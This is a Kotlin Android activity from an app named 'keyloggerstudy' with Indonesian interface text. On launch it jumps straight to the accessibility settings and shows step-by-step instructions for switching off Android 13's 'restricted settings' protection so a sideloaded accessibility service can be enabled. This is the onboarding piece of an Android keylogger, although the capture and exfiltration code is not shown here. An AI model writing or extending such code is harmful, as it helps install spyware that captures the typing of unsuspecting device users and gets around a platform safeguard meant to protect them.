package com.example.keyloggerstudy

import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.TextView

class MainActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // Otomatis memicu intent ke pengaturan aksesibilitas saat aplikasi dibuka
        try {
            val settingsIntent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(settingsIntent)
        } catch (e: Exception) {
            e.printStackTrace()
        }

        val layout = android.widget.LinearLayout(this).apply {
            orientation = android.widget.LinearLayout.VERTICAL
            setPadding(40, 40, 40, 40)
        }

        val title = TextView(this).apply {
            text = "Struktur Keylogger Study"
            textSize = 20f
        }
        layout.addView(title)

        val desc = TextView(this).apply {
            text = "\nPanduan Khusus Android 13+ (Restricted Settings):\n\n1. Ketuk tombol 'Buka Info Aplikasi' di bawah.\n2. Ketuk titik tiga di pojok kanan atas.\n3. Pilih 'Izinkan pengaturan terbatas' (Allow restricted settings).\n4. Setelah diizinkan, baru ketuk 'Buka Pengaturan Aksesibilitas' dan aktifkan layanan."
            textSize = 14f
        }
        layout.addView(desc)

        val btnAppInfo = Button(this).apply {
            text = "1. Buka Info Aplikasi (Izinkan Pengaturan Terbatas)"
            setOnClickListener {
                val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                    data = android.net.Uri.parse("package:$packageName")
                }
                startActivity(intent)
            }
        }
        layout.addView(btnAppInfo)

        val space = android.widget.Space(this).apply {
            layoutParams = android.widget.LinearLayout.LayoutParams(
                android.widget.LinearLayout.LayoutParams.MATCH_PARENT,
                20
            )
        }
        layout.addView(space)

        val btn = Button(this).apply {
            text = "2. Buka Pengaturan Aksesibilitas"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }
        }
        layout.addView(btn)

        setContentView(layout)
    }
}
